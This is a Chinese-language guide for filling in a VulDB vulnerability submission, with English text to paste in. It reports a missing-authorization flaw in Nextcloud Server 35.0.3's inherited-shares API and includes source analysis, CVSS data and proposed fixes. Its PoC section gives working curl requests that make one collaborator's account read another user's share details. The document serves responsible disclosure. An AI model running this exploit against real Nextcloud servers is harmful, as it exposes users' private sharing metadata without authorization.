# VulDB 填表：照着拷

提交入口 <https://vuldb.com/?submit>。下面每个【复制 ↓ … 结束】之间的英文原样贴进对应字段，中文只是标注，不要复制。

---

## Entry Type

选 **Vulnerability**。

---

## Entry Title

格式是 `产品名: 漏洞类型`。

【复制 ↓】

Nextcloud Server: Missing Authorization in Share API

【结束】

---

## Affected Software

产品名填 **Nextcloud Server**（VulDB 库里已有这个产品，名称必须完全一致，包括大小写和空格）。

版本填 **35.0.3**。

如果表单把产品和版本分成两格，就分开放。

---

## Vendor URL

【复制 ↓】

https://github.com/nextcloud/server

【结束】

---

## CWE

填 **862**。

找不到 862 就填 **639**。

不要填 200。那是后果不是缺陷，审核员会改。

---

## CVSS Vector

VulDB 用的是 3.1 向量字符串，要带 `CVSS:3.1/` 前缀。

【复制 ↓】

CVSS:3.1/AV:N/AC:L/PR:L/UI:N/S:U/C:L/I:N/A:N

【结束】

分值 **4.3（Medium）**。

填报时注意：这个向量在 3.1 下算出来是 4.3，和 3.0 同分，但字符串前缀必须是 `CVSS:3.1`，否则 VulDB 的校验会报错。

---

## Summary

VulDB 的摘要走 CNA 模板，句式不能随便改。这段已经按模板写好。

【复制 ↓】

A vulnerability was found in Nextcloud Server 35.0.3. It has been rated as medium. This vulnerability affects the function getInheritedShares of the file apps/files_sharing/lib/Controller/ShareAPIController.php. The manipulation of the argument path leads to missing authorization. It is possible to launch the attack remotely. The exploit has been disclosed to the public and may be used.

【结束】

---

## Vulnerability Details

这是最重要的字段。写成一段连续文本，VulDB 会转成纯文本，别指望 Markdown 的表格和缩进。

【复制 ↓】

The endpoint GET /ocs/v2.php/apps/files_sharing/api/v1/shares/inherited walks up the ancestor chain of the supplied path and formats every share found on each ancestor. It performs this walk impersonating the real owner of the node and never calls canAccessShare, unlike the six other share reading paths in the same controller.

Source location: apps/files_sharing/lib/Controller/ShareAPIController.php, function getInheritedShares() at line 1127. The reshare permission guard sits at line 1139. The owner switch happens at line 1147. The ancestor walk is the loop at line 1166. The vulnerable call is line 1181: getFormattedShares($owner, $node, false, true).

getFormattedShares is declared at line 1041 with the signature (string $viewer, $node = null, bool $sharedWithMe = false, bool $reShares = false, bool $subFiles = false, bool $includeTags = false). The call therefore binds $viewer to the real owner, $reShares to true and $subFiles to false, which reaches ShareManager::getSharesBy with $reshares = true.

In lib/private/Share20/DefaultShareProvider.php the uid constraint is applied on two conditions only: when $reshares is false (line 739), or when $reshares is true and $node is null (line 742). getInheritedShares satisfies neither. It passes $reshares = true and always supplies a node, so control falls through both branches and the query is constrained by file_source alone (line 754). Because the viewer is the real owner, the result set is every share that exists on that ancestor, not the subset the requesting account is permitted to read.

The formatted rows are returned to the caller, so the response contains share_with, share_with_displayname_unique, note, label, permissions, expiration, file_target, storage_id and the ancestor item_source.

Precondition: line 1139 requires PERMISSION_SHARE on the requested node, so the attacker must be a recipient of a share that carries the reshare bit. A recipient holding only read permissions is rejected at that line. The attacker is therefore a collaborating user, not an anonymous party and not an administrator.

Scope boundaries that were checked and are not part of this report: file contents are not returned, link share tokens and passwords are null in the response, and can_edit and can_delete are false throughout, so there is no write primitive.

Verification: performed on Nextcloud Server 35.0.3 deployed from the official nextcloud:apache image with sqlite, on a fresh instance, with four accounts. Against ancestor folder /A the requesting account receives HTTP 404 from GET /shares?path=/A, and HTTP 200 with carol's share entry from GET /shares/inherited?path=/C. Deleting the target share makes the second call return an empty data array, and recreating it with a different note makes the note appear immediately, which rules out caching.

【结束】

---

## PoC / Exploit

【复制 ↓】

Full runnable script: https://github.com/ZSH402/HackerOne-submission-Nextcloud-server/blob/main/poc/nextcloud-repro.sh

It provisions the container, creates four accounts, builds the folder structure, creates both shares, and prints every request together with its real response. Runtime is about two minutes. Ports and passwords are set at the top of the script.

Manual sequence, $B is the instance base URL:

Step 1. As alice, create /A and /A/C.
curl -u 'alice:Pass-alice-123!' -X MKCOL "$B/remote.php/dav/files/alice/A"
curl -u 'alice:Pass-alice-123!' -X MKCOL "$B/remote.php/dav/files/alice/A/C"

Step 2. As alice, share /A/C with bob and grant the reshare bit (permissions 17 = READ|SHARE).
curl -u 'alice:Pass-alice-123!' -H 'OCS-APIRequest: true' -H 'Accept: application/json' -X POST "$B/ocs/v2.php/apps/files_sharing/api/v1/shares" -d 'path=/A/C&shareType=0&shareWith=bob&permissions=17'

Step 3. As alice, share /A with carol. This is the entry that leaks.
curl -u 'alice:Pass-alice-123!' -H 'OCS-APIRequest: true' -H 'Accept: application/json' -X POST "$B/ocs/v2.php/apps/files_sharing/api/v1/shares" -d 'path=/A&shareType=0&shareWith=carol&permissions=1&note=MARKER-Q3-budget'

Step 4. As bob, try to list /A. Control request, he has no access.
curl -u 'bob:Pass-bob-123!' -H 'OCS-APIRequest: true' -H 'Accept: application/json' "$B/ocs/v2.php/apps/files_sharing/api/v1/shares?path=/A"
Response: {"ocs":{"meta":{"status":"failure","statuscode":404,"message":"Wrong path, file\/folder does not exist"},"data":[]}}

Step 5. As bob, call the inherited endpoint on the path he does hold, which is /C.
curl -u 'bob:Pass-bob-123!' -H 'OCS-APIRequest: true' -H 'Accept: application/json' "$B/ocs/v2.php/apps/files_sharing/api/v1/shares/inherited?path=/C"
Response: HTTP 200, data contains an entry with id 2, uid_owner alice, share_with carol, note MARKER-Q3-budget, file_target /A, storage_id home::alice, token null, via_path /C.

Step 6. Rule out caching. Delete carol's share and replay step 5. The response becomes data: [].
curl -u 'alice:Pass-alice-123!' -H 'OCS-APIRequest: true' -H 'Accept: application/json' -X DELETE "$B/ocs/v2.php/apps/files_sharing/api/v1/shares/2"
Recreate the share with note=MARKER-Q3-RESTORED and replay step 5 again. The entry returns carrying the new note, so the response is built per request from the share row.

Step 7. Precondition check. Create a read-only share of /A/C for dave and have him call the same endpoint. It terminates before the share lookup and returns HTTP 500 with statuscode 996 from an uncaught SharingRightsException rather than a 403, which shows the reshare guard is enforced.

Screenshots of steps 4, 5, 6 and the link share case are in the evidence directory of the repository.

【结束】

---

## Solution

【复制 ↓】

Option A, scoped to the vulnerable route. In apps/files_sharing/lib/Controller/ShareAPIController.php, filter each formatted entry at line 1181 before appending it, matching what the other six reading paths already do:

foreach ($nodes as $node) {
    $getShares = $this->getFormattedShares($owner, $node, false, true);
    foreach ($getShares as $share) {
        if (!$this->canAccessShare($share)) {
            continue;
        }
        $shares[] = $share;
    }
}

Option B, at the source of the gap. In lib/private/Share20/DefaultShareProvider.php line 741, apply the owner/initiator constraint also when a node is supplied:

if ($reshares === false) {
    $qb->andWhere($qb->expr()->eq('uid_initiator', $qb->createNamedParameter($userId)));
} else {
    $qb->andWhere(
        $qb->expr()->orX(
            $qb->expr()->eq('uid_owner', $qb->createNamedParameter($userId)),
            $qb->expr()->eq('uid_initiator', $qb->createNamedParameter($userId))
        )
    );
}

Option B changes behaviour for every caller that passes $reshares = true with a node and needs the sharing test suite to run first. Option A is safe for a point release.

【结束】

---

## References

【复制 ↓】

https://github.com/nextcloud/server/blob/master/apps/files_sharing/lib/Controller/ShareAPIController.php
https://github.com/nextcloud/server/blob/master/lib/private/Share20/DefaultShareProvider.php
https://cwe.mitre.org/data/definitions/862.html
https://github.com/ZSH402/HackerOne-submission-Nextcloud-server

【结束】

---

## Credit / Discovered by

填你想署的名字。这个名字会进 CVE 记录。

---

## Want a CVE

**必须勾选。** 不勾就不会分配 CVE。

---

## 提交前自查

- CWE 填了 862，不是空的
- CVSS 字符串带 `CVSS:3.1/` 前缀，算出来是 4.3
- 版本号 35.0.3 出现在摘要和详情里
- 产品名完全写作 `Nextcloud Server`
- Want a CVE 已勾选
- 摘要句式和 CNA 模板一致，没有 "we found" 这种主观表述
- 详情里没有表格和缩进（VulDB 会转纯文本）
